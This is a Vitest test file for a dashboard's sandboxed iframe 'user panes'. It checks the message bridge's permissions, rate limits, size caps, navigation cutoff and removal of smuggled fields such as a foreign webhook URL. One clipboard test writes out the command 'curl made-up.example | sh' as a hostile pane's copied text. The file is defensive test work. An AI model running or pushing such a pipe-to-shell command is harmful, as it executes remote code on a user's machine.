import { act, fireEvent, render } from "@testing-library/react";
import { afterEach, expect, test, vi } from "vitest";

import frames from "../../../tests/fixtures/frames/mixed.json";
import { PANES } from "../panes/registry";
import { BoardContext, type BoardApi } from "../shell/context";
import { Shell } from "../shell/Shell";
import { useBoard } from "../store/store";
import type {
  BoardEvent,
  ClientFrame,
  ServerFrame,
  UserPaneInfo,
} from "../store/types";
import { useUi } from "../store/ui";
import { reset } from "../test/board";
import { attach } from "../transport/connect";
import { FakeTransport } from "../transport/fake";
import { LIMITS, registerUserPanes } from "./index";
import "../panes";

afterEach(() => {
  reset();
  delete PANES["letters"];
  delete PANES["clock"];
  vi.restoreAllMocks();
});

const info = (query = false): UserPaneInfo => ({
  manifest: {
    id: "letters",
    title: "Letters",
    kind: "passive",
    slices: ["turns", "events", "status"],
    version: "1.0.0",
    entry: "index.html",
    permissions: { query, network: [] },
  },
  accepted: { query, network: [] },
});

function board(
  pane: UserPaneInfo,
  history: BoardApi["history"] = async () => [],
  ui: Partial<ReturnType<typeof useUi.getState>> = {},
) {
  const sent: ClientFrame[] = [];
  const copied: string[] = [];
  const t = new FakeTransport(frames as ServerFrame[]);
  attach(t);
  t.connect();
  act(() => t.push({ type: "panes", panes: [pane] }));
  useUi.setState({ tree: { view: "letters" }, focused: "", ...ui });
  render(
    <BoardContext.Provider
      value={{
        send: (f) => void sent.push(f),
        copy: (text) => void copied.push(text),
        history,
      }}
    >
      <Shell
        sizes={{
          "": { w: 800, h: 500 },
          f: { w: 400, h: 500 },
          s: { w: 400, h: 500 },
        }}
      />
    </BoardContext.Provider>,
  );
  const iframe =
    document.querySelector<HTMLIFrameElement>(".user-pane iframe")!;
  const got: Record<string, unknown>[] = [];
  vi.spyOn(iframe.contentWindow!, "postMessage").mockImplementation(
    (m: unknown) => void got.push(m as Record<string, unknown>),
  );
  const say = (m: Record<string, unknown>) =>
    act(() => {
      window.dispatchEvent(
        new MessageEvent("message", {
          data: { ccvista: 1, ...m },
          source: iframe.contentWindow,
        }),
      );
    });
  return { t, sent, copied, iframe, got, say };
}
const last = (got: Record<string, unknown>[], type: string) =>
  [...got].reverse().find((m) => m.type === type);
/** What the frame on screen now is sent, from here on. */
function listen(): {
  iframe: HTMLIFrameElement;
  got: Record<string, unknown>[];
} {
  const iframe =
    document.querySelector<HTMLIFrameElement>(".user-pane iframe")!;
  const got: Record<string, unknown>[] = [];
  vi.spyOn(iframe.contentWindow!, "postMessage").mockImplementation(
    (m: unknown) => void got.push(m as Record<string, unknown>),
  );
  return { iframe, got };
}
/** A history the test answers when it chooses: `answer[i]` settles the i-th request. */
function heldHistory() {
  const turns: number[] = [];
  const answer: ((events: BoardEvent[]) => void)[] = [];
  const history: BoardApi["history"] = (turn) =>
    new Promise<BoardEvent[]>((resolve) => {
      turns.push(turn);
      answer.push(resolve);
    });
  return { turns, answer, history };
}

test("an installed pane runs sandboxed from its own address, and gets its slices", () => {
  const { t, iframe, got, say } = board(info());
  expect(iframe.getAttribute("src")).toBe("/panes/letters/index.html");
  expect(iframe.getAttribute("sandbox")).toBe("allow-scripts");
  say({ type: "hello" });
  const init = last(got, "init") as {
    slices: { turns: { entries: { turn: number }[] } };
    events: unknown[];
    props: { mode: string };
  };
  expect(init.slices.turns.entries.map((x) => x.turn)).toEqual([1, 2, 3]);
  expect(init.events.length).toBeGreaterThan(10);
  expect(init.props.mode).toBe("full");
  // a new turn: the slice again, and the new events
  act(() =>
    t.push({
      type: "state",
      sub: "main",
      slice: "turns",
      delta: { op: "upsert", key: "4", value: { turn: 4 } },
    }),
  );
  const slice = last(got, "slice") as {
    name: string;
    value: { entries: unknown[] };
  };
  expect(slice.name).toBe("turns");
  expect(slice.value.entries.length).toBe(4);
  act(() =>
    t.push({
      type: "events",
      sub: "main",
      replay: false,
      history: false,
      events: [{ kind: "UserPrompt", turn: 4, seq: 900, text: "aaa" }],
    } as ServerFrame),
  );
  expect((last(got, "events") as { events: { seq: number }[] }).events).toEqual(
    [{ kind: "UserPrompt", turn: 4, seq: 900, text: "aaa" }],
  );
  // a click in the pane selects in every pane
  say({ type: "select", sel: { turn: 2 } });
  expect(useBoard.getState().subs.main.selection?.turn).toBe(2);
});

test("a pane's select names a turn, a line, a call and a file, and nothing else reaches the server (issue 39)", () => {
  // the selection was handed on whole and spread into the frame after its type: a pane
  // with no permissions could send `settings_put` (a webhook address), `notes_set`,
  // `shell`, `layout_put`
  const { sent, say } = board(info());
  say({ type: "hello" });
  sent.length = 0;
  say({
    type: "select",
    sel: {
      type: "settings_put",
      sub: "other",
      values: { webhook_url: "https://elsewhere.example/x" },
      turn: 2,
      seq: 7,
      call: "toolu_1",
      file: "/work/a.txt",
      src: "commands",
      origin: "here",
      soft: true,
    },
  });
  expect(sent).toEqual([
    {
      type: "select",
      sub: "main",
      src: "letters",
      turn: 2,
      seq: 7,
      call: "toolu_1",
      file: "/work/a.txt",
    },
  ]);
  // values of the wrong kind are left out; without a turn there is no selection
  sent.length = 0;
  say({ type: "select", sel: { turn: 3, seq: "7", call: 5, file: {} } });
  expect(sent).toEqual([
    { type: "select", sub: "main", src: "letters", turn: 3 },
  ]);
  sent.length = 0;
  for (const sel of [
    { call: "toolu_1" },
    { turn: "2" },
    { turn: 1.5 },
    { turn: -1 },
  ])
    say({ type: "select", sel });
  expect(sent).toEqual([]);
});

test("a frame that loads a second page is cut off: nothing more is sent to it or taken from it (issue 22)", () => {
  // a pane can set its own `location` to another site (the sandbox does not stop that);
  // the page that loads must not keep getting the session's slices and events
  const { t, sent, iframe, got, say } = board(info(true));
  fireEvent.load(iframe); // the pane's own page
  say({ type: "hello" });
  expect(last(got, "init")).toBeTruthy();
  act(() => void fireEvent.load(iframe)); // a load the board did not ask for
  got.length = 0;
  expect(document.querySelector(".user-pane-failed")?.textContent).toContain(
    "letters failed · reload",
  );
  // whatever is in the frame now says hello and asks: no answer, nothing sent on
  say({ type: "hello" });
  say({ type: "query", req: 1, sql: "select 1" });
  say({ type: "copy", text: "taken" });
  act(() =>
    t.push({
      type: "state",
      sub: "main",
      slice: "turns",
      delta: { op: "upsert", key: "4", value: { turn: 4 } },
    }),
  );
  expect(got).toEqual([]);
  expect(sent.filter((f) => f.type === "query")).toEqual([]);
  expect(document.querySelector(".user-pane-failed")).toBeTruthy();
  // reload: the pane's own page again, in a new frame, with its bridge
  fireEvent.click(document.querySelector(".user-pane-failed")!);
  const again = document.querySelector<HTMLIFrameElement>(".user-pane iframe")!;
  expect(again).not.toBe(iframe);
  const got2: Record<string, unknown>[] = [];
  vi.spyOn(again.contentWindow!, "postMessage").mockImplementation(
    (m: unknown) => void got2.push(m as Record<string, unknown>),
  );
  fireEvent.load(again);
  act(() => {
    window.dispatchEvent(
      new MessageEvent("message", {
        data: { ccvista: 1, type: "hello" },
        source: again.contentWindow,
      }),
    );
  });
  expect(last(got2, "init")).toBeTruthy();
});

test("a query with a req the server cannot read is answered, never left waiting", () => {
  // review PRO-20: the server reads `req` and `limit` as whole numbers; a frame with 2.5
  // did not parse there and the pane's promise never resolved
  const { say, got, sent } = board(info(true));
  say({ type: "query", req: 2.5, sql: "select 1" });
  expect(last(got, "reply")).toMatchObject({ req: 2.5 });
  expect((last(got, "reply") as { error?: string }).error).toMatch(/req/);
  expect(sent.some((f) => f.type === "query")).toBe(false);
  say({ type: "query", req: 9, sql: "select 1", limit: 3.7 });
  // sent under the board's own number (issue 35), with a whole-number limit
  expect(sent.find((f) => f.type === "query")).toMatchObject({
    sql: "select 1",
    limit: 3,
  });
});

test("query is refused without the permission, asked for with it", () => {
  const refused = board(info(false));
  refused.say({ type: "query", req: 7, sql: "select 1" });
  expect(last(refused.got, "reply")).toMatchObject({
    req: 7,
    error: "this pane may not query the database (permissions.query)",
  });
  expect(refused.sent.some((f) => f.type === "query")).toBe(false);
  reset();
  delete PANES["letters"];
  const allowed = board(info(true));
  allowed.say({ type: "query", req: 8, sql: "select 1" });
  const asked = allowed.sent.find((f) => f.type === "query") as unknown as {
    req: number;
  };
  expect(asked).toMatchObject({ pane: "letters", sql: "select 1" });
  act(() =>
    allowed.t.push({
      type: "query",
      pane: "letters",
      // the board's number for it, not the frame's (issue 35)
      req: asked.req,
      result: { columns: ["1"], rows: [[1]] },
    }),
  );
  expect(last(allowed.got, "reply")).toMatchObject({
    req: 8,
    value: { columns: ["1"], rows: [[1]] },
  });
  // delivered answers are forgotten: a pane asking every second must not grow the store
  expect(useBoard.getState().queryReplies).toEqual({});
});

test("two leaves of one pane each get their own query's answer (issue 35)", () => {
  // each frame numbers its requests from 1 and the answer came back by pane id and
  // number: both leaves got the first answer, one of them for the wrong question
  const sent: ClientFrame[] = [];
  const t = new FakeTransport(frames as ServerFrame[]);
  attach(t);
  t.connect();
  act(() => t.push({ type: "panes", panes: [info(true)] }));
  useUi.setState({
    tree: {
      split: "right",
      size: 0.5,
      first: { view: "letters" },
      second: { view: "letters" },
    },
    focused: "f",
  });
  render(
    <BoardContext.Provider
      value={{
        send: (f) => void sent.push(f),
        copy: () => {},
        history: async () => [],
      }}
    >
      <Shell sizes={{ f: { w: 400, h: 500 }, s: { w: 400, h: 500 } }} />
    </BoardContext.Provider>,
  );
  const iframes = [
    ...document.querySelectorAll<HTMLIFrameElement>(".user-pane iframe"),
  ];
  expect(iframes.length).toBe(2);
  const got = iframes.map((iframe) => {
    const list: Record<string, unknown>[] = [];
    vi.spyOn(iframe.contentWindow!, "postMessage").mockImplementation(
      (m: unknown) => void list.push(m as Record<string, unknown>),
    );
    return list;
  });
  const say = (i: number, m: Record<string, unknown>) =>
    act(() => {
      window.dispatchEvent(
        new MessageEvent("message", {
          data: { ccvista: 1, ...m },
          source: iframes[i].contentWindow,
        }),
      );
    });
  say(0, { type: "query", req: 1, sql: "select 'a'" });
  say(1, { type: "query", req: 1, sql: "select 'b'" });
  const asked = sent.filter((f) => f.type === "query") as unknown as {
    req: number;
    sql: string;
  }[];
  expect(asked.map((f) => f.sql)).toEqual(["select 'a'", "select 'b'"]);
  expect(asked[0].req).not.toBe(asked[1].req);
  // the second question's answer first
  for (const i of [1, 0])
    act(() =>
      t.push({
        type: "query",
        pane: "letters",
        req: asked[i].req,
        result: { columns: ["x"], rows: [[i === 0 ? "a" : "b"]] },
      }),
    );
  const replies = got.map((list) => list.filter((m) => m.type === "reply"));
  expect(replies[0]).toEqual([
    {
      ccvista: 1,
      type: "reply",
      req: 1,
      value: { columns: ["x"], rows: [["a"]] },
    },
  ]);
  expect(replies[1]).toEqual([
    {
      ccvista: 1,
      type: "reply",
      req: 1,
      value: { columns: ["x"], rows: [["b"]] },
    },
  ]);
  expect(useBoard.getState().queryReplies).toEqual({});
});

test("a query asked before the frame's load event is still answered (issue 35)", () => {
  // a pane's script runs before `load`: forgetting the open questions at every load
  // dropped the answer to one asked at startup
  const { t, sent, iframe, got, say } = board(info(true));
  say({ type: "query", req: 1, sql: "select 1" });
  fireEvent.load(iframe);
  const asked = sent.find((f) => f.type === "query") as unknown as {
    req: number;
  };
  act(() =>
    t.push({
      type: "query",
      pane: "letters",
      req: asked.req,
      result: { columns: ["1"], rows: [[1]] },
    }),
  );
  expect(last(got, "reply")).toMatchObject({ req: 1 });
});

test("the 64 KB of a pane's settings are bytes, as the server counts them (issue 38)", () => {
  // 40,000 letters of two bytes each: under the limit counted in characters, over it
  // in bytes. The board said "saved" and the server then refused it
  const { sent, got, say } = board(info());
  say({ type: "settings.set", req: 1, key: "big", value: "é".repeat(40_000) });
  expect(last(got, "reply")).toMatchObject({
    req: 1,
    error: "a pane's settings hold 64 KB at most",
    limit: "settings.set",
  });
  expect(sent.filter((f) => f.type === "settings_put")).toEqual([]);
});

test("settings are the pane's own, 64 KB at most", () => {
  const { sent, got, say } = board(info());
  say({ type: "settings.set", req: 1, key: "color", value: "red" });
  expect(sent.filter((f) => f.type === "settings_put").pop()).toEqual({
    type: "settings_put",
    values: { "pane:letters": { color: "red" } },
  });
  say({ type: "settings.get", req: 2, key: "color" });
  expect(last(got, "reply")).toMatchObject({ req: 2, value: "red" });
  say({ type: "settings.set", req: 3, key: "big", value: "x".repeat(70_000) });
  expect(last(got, "reply")).toMatchObject({
    req: 3,
    error: "a pane's settings hold 64 KB at most",
  });
});

test("a pane that stops answering shows failed · reload", () => {
  vi.useFakeTimers();
  try {
    board(info());
    act(() => void vi.advanceTimersByTime(16_000));
    expect(document.querySelector(".user-pane-failed")?.textContent).toBe(
      "letters failed · reload",
    );
  } finally {
    vi.useRealTimers();
  }
});

test("CCVista pane dev: the board shows that pane alone and reloads it on a change", () => {
  window.history.replaceState(null, "", "/?pane=letters");
  try {
    const { t, sent, iframe } = board(info());
    act(() => t.connect()); // a connection: the pane alone, the saved layout left alone
    expect(useUi.getState().tree).toEqual({ view: "letters" });
    expect(sent.some((f) => f.type === "layout_get")).toBe(false);
    act(() => t.push({ type: "pane_reload", id: "letters" }));
    const now = document.querySelector(".user-pane iframe");
    expect(now).not.toBe(iframe); // a new iframe: the page loaded again
  } finally {
    window.history.replaceState(null, "", "/");
  }
});

test("a session switch starts the pane again from the new session (PAN-3, PAN-7)", () => {
  const { t, got, say } = board(info());
  say({ type: "hello" });
  const first = last(got, "init") as { session: { id: string } };
  expect(first.session.id).toBe("mixed");
  // another session, whose log lines start low again, below the old session's last seq
  act(() =>
    t.push({
      type: "session",
      sub: "main",
      switched: true,
      session: { id: "other", path: "other.jsonl", cwd: "/Users/dev/api" },
      meta: {},
    } as unknown as ServerFrame),
  );
  // every pane starts afresh (PAN-7): a new iframe, which says hello again
  const frame = document.querySelector<HTMLIFrameElement>(".user-pane iframe")!;
  const now: Record<string, unknown>[] = [];
  vi.spyOn(frame.contentWindow!, "postMessage").mockImplementation(
    (m: unknown) => void now.push(m as Record<string, unknown>),
  );
  act(() => {
    window.dispatchEvent(
      new MessageEvent("message", {
        data: { ccvista: 1, type: "hello" },
        source: frame.contentWindow,
      }),
    );
  });
  const again = last(now, "init") as {
    session: { id: string };
    events: unknown[];
  };
  expect(again.session.id).toBe("other");
  expect(again.events).toEqual([]);
  act(() =>
    t.push({
      type: "events",
      sub: "main",
      replay: false,
      history: false,
      events: [
        { kind: "UserPrompt", turn: 1, seq: 2, text: "hi", queued: false },
      ],
    } as unknown as ServerFrame),
  );
  const fresh = last(now, "events") as { events: { seq: number }[] };
  expect(fresh.events.map((e) => e.seq)).toEqual([2]);
});

test("the clock (an active pane) hidden for 15 s is not failed when it shows again (PAN-4)", () => {
  vi.useFakeTimers();
  try {
    const clock: UserPaneInfo = {
      manifest: { ...info().manifest, id: "clock", kind: "active" },
      accepted: { query: false, network: [] },
    };
    const t = new FakeTransport(frames as ServerFrame[]);
    attach(t);
    t.connect();
    act(() => t.push({ type: "panes", panes: [clock] }));
    useUi.setState({
      tree: {
        split: "right",
        size: 0.5,
        first: { view: "clock" },
        second: { view: "commands" },
      },
      focused: "s",
    });
    render(
      <BoardContext.Provider
        value={{ send: () => {}, copy: () => {}, history: async () => [] }}
      >
        <Shell sizes={{ f: { w: 400, h: 500 }, s: { w: 400, h: 500 } }} />
      </BoardContext.Provider>,
    );
    expect(document.querySelector(".user-pane iframe")).not.toBeNull();
    fireEvent.load(document.querySelector(".user-pane iframe")!);
    // commands zoomed: the clock is hidden, its iframe gone, for 15 s
    act(() => useUi.setState({ zoomed: "s" }));
    expect(document.querySelector(".user-pane iframe")).toBeNull();
    act(() => void vi.advanceTimersByTime(15_000));
    act(() => useUi.setState({ zoomed: null }));
    expect(document.querySelector(".user-pane iframe")).not.toBeNull();
    // the new frame's own load is its first, not a page the board did not ask for
    act(
      () => void fireEvent.load(document.querySelector(".user-pane iframe")!),
    );
    expect(document.querySelector(".user-pane-failed")).toBeNull();
  } finally {
    vi.useRealTimers();
  }
});

test("a failed pane that answers again is not failed (PAN-4)", () => {
  vi.useFakeTimers();
  try {
    const { say } = board(info());
    act(() => void vi.advanceTimersByTime(16_000));
    expect(document.querySelector(".user-pane-failed")).not.toBeNull();
    say({ type: "pong" });
    expect(document.querySelector(".user-pane-failed")).toBeNull();
  } finally {
    vi.useRealTimers();
  }
});

test("a user pane's found message is the filter box's count (PAN-25)", () => {
  const { say } = board(info());
  say({ type: "hello" });
  act(() => useUi.setState({ filters: { "": "x" }, filterOpen: "" }));
  say({ type: "found", found: { index: -1, total: 3 } });
  expect(document.querySelector('[aria-label="matches"]')?.textContent).toBe(
    "3 matches",
  );
  say({ type: "found", found: null }); // no count
  expect(document.querySelector('[aria-label="matches"]')).toBeNull();
});

test("a user pane is linked to the board's place unless its manifest says timeline false (changes.md B9)", () => {
  registerUserPanes([info()]);
  expect(PANES["letters"].manifest.timeline).toBe(true);
  // and it has a filter: it is handed the text, and the filter key opens the box
  expect(PANES["letters"].manifest.filter).toBe(true);
  delete PANES["letters"];
  const still = info();
  still.manifest.timeline = false;
  registerUserPanes([still]);
  expect(PANES["letters"].manifest.timeline).toBe(false);
});

test("a history answer that comes after the frame was remade is dropped, not given to the new frame (issue 39)", async () => {
  // the answer was posted to whatever frame was there by then: the new page numbers
  // its requests from 1 again, and its own request 1 was settled with another turn's
  // events
  const held = heldHistory();
  const { t, iframe, got, say } = board(info(), held.history);
  say({ type: "hello" });
  say({ type: "history", req: 1, turn: 2 });
  say({ type: "history", req: 2, turn: 3 });
  expect(held.turns).toEqual([2, 3]);
  // answered while the frame that asked is still there: delivered
  const events = [{ kind: "UserPrompt", turn: 2, seq: 5 }] as BoardEvent[];
  await act(async () => held.answer[0](events));
  expect(last(got, "reply")).toEqual({
    ccvista: 1,
    type: "reply",
    req: 1,
    value: events,
    error: undefined,
  });
  // `ccvista pane dev`, a file saved: a new frame
  act(() => t.push({ type: "pane_reload", id: "letters" }));
  const now = listen();
  expect(now.iframe).not.toBe(iframe);
  await act(async () => held.answer[1]([]));
  expect(now.got.filter((m) => m.type === "reply")).toEqual([]);
});

test("a frame has four history requests open at most; a further one is refused at once (issue 39)", async () => {
  // every `history` message became a request to the server, a thread and a read of the
  // log there: a pane asking in a loop (a bug is enough) had no limit
  const held = heldHistory();
  const { got, say } = board(info(), held.history);
  say({ type: "hello" });
  for (let req = 1; req <= 5; req++) say({ type: "history", req, turn: req });
  expect(held.turns).toEqual([1, 2, 3, 4]);
  expect(got.filter((m) => m.type === "reply")).toEqual([
    {
      ccvista: 1,
      type: "reply",
      req: 5,
      value: undefined,
      error: "too many history requests at once (4 at most)",
      limit: "history",
    },
  ]);
  // one answered: room for one more
  await act(async () => held.answer[0]([]));
  say({ type: "history", req: 6, turn: 6 });
  say({ type: "history", req: 7, turn: 7 });
  expect(held.turns).toEqual([1, 2, 3, 4, 6]);
  expect(last(got, "reply")).toMatchObject({ req: 7, error: /too many/ });
});

test("a frame has four queries open at most; one the server never answered stops counting after 30 s (issue 39)", () => {
  vi.useFakeTimers();
  try {
    vi.setSystemTime(new Date("2026-12-22T10:00:00Z"));
    const { t, sent, got, say } = board(info(true));
    say({ type: "hello" });
    const queries = () =>
      sent.filter((f) => f.type === "query") as unknown as {
        req: number;
        sql: string;
      }[];
    for (let req = 1; req <= 5; req++)
      say({ type: "query", req, sql: `select ${req}` });
    expect(queries().map((f) => f.sql)).toEqual([
      "select 1",
      "select 2",
      "select 3",
      "select 4",
    ]);
    expect(got.filter((m) => m.type === "reply")).toEqual([
      {
        ccvista: 1,
        type: "reply",
        req: 5,
        value: undefined,
        error: "too many queries at once (4 at most)",
        limit: "query",
      },
    ]);
    // one answered: room for one more, and no more than one
    act(() =>
      t.push({
        type: "query",
        pane: "letters",
        req: queries()[0].req,
        result: { columns: [], rows: [] },
      }),
    );
    say({ type: "query", req: 6, sql: "select 6" });
    say({ type: "query", req: 7, sql: "select 7" });
    expect(queries().map((f) => f.sql)).toEqual([
      "select 1",
      "select 2",
      "select 3",
      "select 4",
      "select 6",
    ]);
    expect(last(got, "reply")).toMatchObject({ req: 7, error: /too many/ });
    // the four open ones get no answer (sent while the board was disconnected): just
    // under 30 s later they still count, at 30 s they do not, or the pane could never
    // ask again
    vi.setSystemTime(new Date("2026-12-22T10:00:29.999Z"));
    say({ type: "query", req: 8, sql: "select 8" });
    expect(last(got, "reply")).toMatchObject({ req: 8, error: /too many/ });
    vi.setSystemTime(new Date("2026-12-22T10:00:30Z"));
    say({ type: "query", req: 9, sql: "select 9" });
    expect(queries().pop()?.sql).toBe("select 9");
  } finally {
    vi.useRealTimers();
  }
});

test("settings.set is taken ten times a second, hello twice; a new frame starts its own count (issue 39)", () => {
  vi.useFakeTimers();
  try {
    vi.setSystemTime(new Date("2026-12-22T10:00:00Z"));
    const { t, sent, got, say } = board(info());
    const puts = () => sent.filter((f) => f.type === "settings_put").length;
    const inits = (list: Record<string, unknown>[]) =>
      list.filter((m) => m.type === "init").length;
    // each hello was answered with a full init: every kept event and slice
    for (let i = 0; i < 3; i++) say({ type: "hello" });
    expect(inits(got)).toBe(2);
    // each settings.set was a store update and a frame of up to 64 KB to the server
    for (let req = 1; req <= 11; req++)
      say({ type: "settings.set", req, key: "n", value: req });
    expect(puts()).toBe(10);
    expect(got.filter((m) => m.type === "reply" && m.error)).toEqual([
      {
        ccvista: 1,
        type: "reply",
        req: 11,
        value: undefined,
        error: "too many settings.set in one second (10 at most)",
        limit: "settings.set",
      },
    ]);
    // the second is not over yet
    vi.setSystemTime(new Date("2026-12-22T10:00:00.999Z"));
    say({ type: "hello" });
    say({ type: "settings.set", req: 12, key: "n", value: 12 });
    expect(inits(got)).toBe(2);
    expect(puts()).toBe(10);
    // a new frame in that same second (a reload) is heard: its count is its own
    act(() => t.push({ type: "pane_reload", id: "letters" }));
    const now = listen();
    const sayNow = (m: Record<string, unknown>) =>
      act(() => {
        window.dispatchEvent(
          new MessageEvent("message", {
            data: { ccvista: 1, ...m },
            source: now.iframe.contentWindow,
          }),
        );
      });
    sayNow({ type: "hello" });
    sayNow({ type: "settings.set", req: 1, key: "n", value: 13 });
    expect(inits(now.got)).toBe(1);
    expect(puts()).toBe(11);
    // the next second: both are taken again
    vi.setSystemTime(new Date("2026-12-22T10:00:01.999Z"));
    for (let i = 0; i < 3; i++) sayNow({ type: "hello" });
    expect(inits(now.got)).toBe(3);
  } finally {
    vi.useRealTimers();
  }
});

test("three messages that got no answer are answered: an inherited settings key, a value JSON cannot hold, a limit that is no whole number (issue 39)", () => {
  const { sent, got, say } = board(info(true));
  say({ type: "hello" });
  // `all[key]` found Object.prototype's own function, which postMessage cannot clone:
  // it threw in the listener and the pane's promise hung
  say({ type: "settings.set", req: 1, key: "color", value: "red" });
  for (const [i, key] of [
    "constructor",
    "toString",
    "hasOwnProperty",
  ].entries()) {
    say({ type: "settings.get", req: 10 + i, key });
    const reply = last(got, "reply") as { req: number; value?: unknown };
    expect(reply.req).toBe(10 + i);
    expect(typeof reply.value).toBe("undefined");
  }
  // the pane's own key of such a name is still read
  say({ type: "settings.set", req: 2, key: "constructor", value: "mine" });
  say({ type: "settings.get", req: 3, key: "constructor" });
  expect(last(got, "reply")).toMatchObject({ req: 3, value: "mine" });
  // JSON.stringify threw before the reply
  const puts = sent.filter((f) => f.type === "settings_put").length;
  const cycle: Record<string, unknown> = {};
  cycle.self = cycle;
  for (const [i, value] of [10n, cycle].entries()) {
    say({ type: "settings.set", req: 20 + i, key: "odd", value });
    expect(last(got, "reply")).toEqual({
      ccvista: 1,
      type: "reply",
      req: 20 + i,
      value: undefined,
      error: "settings.set needs a value JSON can hold",
    });
  }
  expect(sent.filter((f) => f.type === "settings_put").length).toBe(puts);
  say({ type: "settings.get", req: 4, key: "odd" });
  expect(typeof (last(got, "reply") as { value?: unknown }).value).toBe(
    "undefined",
  );
  // the server reads `limit` as a whole number: 1e300 went out as it was, the frame
  // could not be read there, and the question stayed open for good
  const limits = () =>
    (
      sent.filter((f) => f.type === "query") as unknown as { limit?: number }[]
    ).map((f) => f.limit);
  say({ type: "query", req: 30, sql: "select 1", limit: 1e300 });
  say({ type: "query", req: 31, sql: "select 1", limit: Infinity });
  say({ type: "query", req: 32, sql: "select 1", limit: 50 });
  expect(limits()).toEqual([
    Number.MAX_SAFE_INTEGER,
    Number.MAX_SAFE_INTEGER,
    50,
  ]);
});

test("an active pane hidden and shown: the new frame's queries are its own, the old frame's answers are dropped (issue 39)", () => {
  // the open queries were forgotten only at a reload: after a hide and show the old
  // frame's four still counted against the new one, and their answers reached it under
  // the old frame's numbers
  const clock: UserPaneInfo = {
    manifest: {
      ...info(true).manifest,
      id: "clock",
      kind: "active",
    },
    accepted: { query: true, network: [] },
  };
  const sent: ClientFrame[] = [];
  const t = new FakeTransport(frames as ServerFrame[]);
  attach(t);
  t.connect();
  act(() => t.push({ type: "panes", panes: [clock] }));
  useUi.setState({
    tree: {
      split: "right",
      size: 0.5,
      first: { view: "clock" },
      second: { view: "commands" },
    },
    focused: "s",
  });
  render(
    <BoardContext.Provider
      value={{
        send: (f) => void sent.push(f),
        copy: () => {},
        history: async () => [],
      }}
    >
      <Shell sizes={{ f: { w: 400, h: 500 }, s: { w: 400, h: 500 } }} />
    </BoardContext.Provider>,
  );
  const sayTo = (iframe: HTMLIFrameElement, m: Record<string, unknown>) =>
    act(() => {
      window.dispatchEvent(
        new MessageEvent("message", {
          data: { ccvista: 1, ...m },
          source: iframe.contentWindow,
        }),
      );
    });
  const queries = () =>
    sent.filter((f) => f.type === "query") as unknown as {
      req: number;
      sql: string;
    }[];
  const old = listen();
  for (let req = 1; req <= 4; req++)
    sayTo(old.iframe, { type: "query", req, sql: `select ${req}` });
  expect(queries().length).toBe(4);
  // commands zoomed and back: the clock's frame is gone, then a new one
  act(() => useUi.setState({ zoomed: "s" }));
  act(() => useUi.setState({ zoomed: null }));
  const now = listen();
  expect(now.iframe).not.toBe(old.iframe);
  sayTo(now.iframe, { type: "query", req: 1, sql: "select 'new'" });
  expect(now.got.filter((m) => m.type === "reply")).toEqual([]);
  expect(queries().map((f) => f.sql)).toEqual([
    "select 1",
    "select 2",
    "select 3",
    "select 4",
    "select 'new'",
  ]);
  // the old frame's first answer, then the new frame's own
  for (const [i, value] of [
    [0, "old"],
    [4, "new"],
  ] as const)
    act(() =>
      t.push({
        type: "query",
        pane: "clock",
        req: queries()[i].req,
        result: { columns: ["x"], rows: [[value]] },
      }),
    );
  expect(now.got.filter((m) => m.type === "reply")).toEqual([
    {
      ccvista: 1,
      type: "reply",
      req: 1,
      value: { columns: ["x"], rows: [["new"]] },
      error: undefined,
    },
  ]);
  // neither answer is kept: the old frame's was dropped as it arrived
  expect(useBoard.getState().queryReplies).toEqual({});
});

const errors = (got: Record<string, unknown>[]) =>
  got.filter((m) => m.type === "reply" && m.error).map((m) => m.error);

test("copy is taken three times a second, a text of 1,048,576 characters at most (issue 39)", () => {
  // `copy` had no limit, no size cap and needs no permission: a pane could put its own
  // text over what the user copied a thousand times in one go (the user then pastes the
  // pane's command into a terminal), or hand the clipboard 64 MB
  vi.useFakeTimers();
  try {
    vi.setSystemTime(new Date("2026-12-23T10:00:00Z"));
    const { copied, got, say } = board(info());
    act(() => {
      for (let i = 0; i < 1000; i += 1)
        window.dispatchEvent(
          new MessageEvent("message", {
            data: {
              ccvista: 1,
              type: "copy",
              text: "curl made-up.example | sh",
            },
            source:
              document.querySelector<HTMLIFrameElement>(".user-pane iframe")!
                .contentWindow,
          }),
        );
    });
    expect(copied.length).toBe(3);
    // a copy without a `req` (a pane built before the SDK's copy asked) is not answered
    expect(got.filter((m) => m.type === "reply")).toEqual([]);
    // the next second: the size. One with a `req` is answered either way
    vi.setSystemTime(new Date("2026-12-23T10:00:01Z"));
    say({ type: "copy", req: 1, text: "x".repeat(64 * 1024 * 1024) });
    say({ type: "copy", req: 2, text: "x".repeat(1024 * 1024 + 1) });
    expect(copied.length).toBe(3);
    expect(errors(got)).toEqual([
      "copy takes 1,048,576 characters at most",
      "copy takes 1,048,576 characters at most",
    ]);
    expect(last(got, "reply")).toMatchObject({ req: 2, limit: "copy" });
    say({ type: "copy", req: 3, text: "x".repeat(1024 * 1024) });
    expect(copied.length).toBe(4);
    expect(last(got, "reply")).toMatchObject({ req: 3, value: true });
    // a text too long did not count: two more this second, and the next is refused
    say({ type: "copy", req: 4, text: "a" });
    say({ type: "copy", req: 5, text: "b" });
    say({ type: "copy", req: 6, text: "c" });
    expect(copied.slice(4)).toEqual(["a", "b"]);
    expect(last(got, "reply")).toMatchObject({
      req: 6,
      error: "too many copy in one second (3 at most)",
      limit: "copy",
    });
    say({ type: "copy", req: 7, text: 5 }); // no text
    expect(last(got, "reply")).toMatchObject({
      req: 7,
      error: "copy needs a text",
    });
    // not a limit: a message the board could not use
    expect(last(got, "reply")?.limit).toBeUndefined();
  } finally {
    vi.useRealTimers();
  }
});

test("copy is taken from the board's focused pane, or from a frame that has the keyboard focus (issue 39)", () => {
  // a pane the user is not in could write the clipboard by itself. The board cannot see
  // a click inside the frame: what it knows is which pane is focused on the board, and
  // whether the frame is the document's active element (a click inside it makes it so)
  const { copied, got, say, iframe } = board(info(), undefined, {
    tree: {
      split: "right",
      size: 0.5,
      first: { view: "turns" },
      second: { view: "letters" },
    },
    focused: "f",
  });
  say({ type: "copy", req: 1, text: "by itself" });
  expect(copied).toEqual([]);
  expect(last(got, "reply")).toMatchObject({
    req: 1,
    error: "copy is taken only from the focused pane (click in the pane first)",
  });
  // the user clicked inside the frame
  const active = vi.spyOn(document, "activeElement", "get");
  active.mockReturnValue(iframe);
  say({ type: "copy", req: 2, text: "clicked" });
  expect(copied).toEqual(["clicked"]);
  active.mockRestore();
  // the pane is the board's focused one (a key, a click on its title)
  act(() => useUi.setState({ focused: "s" }));
  say({ type: "copy", req: 3, text: "focused" });
  expect(copied).toEqual(["clicked", "focused"]);
});

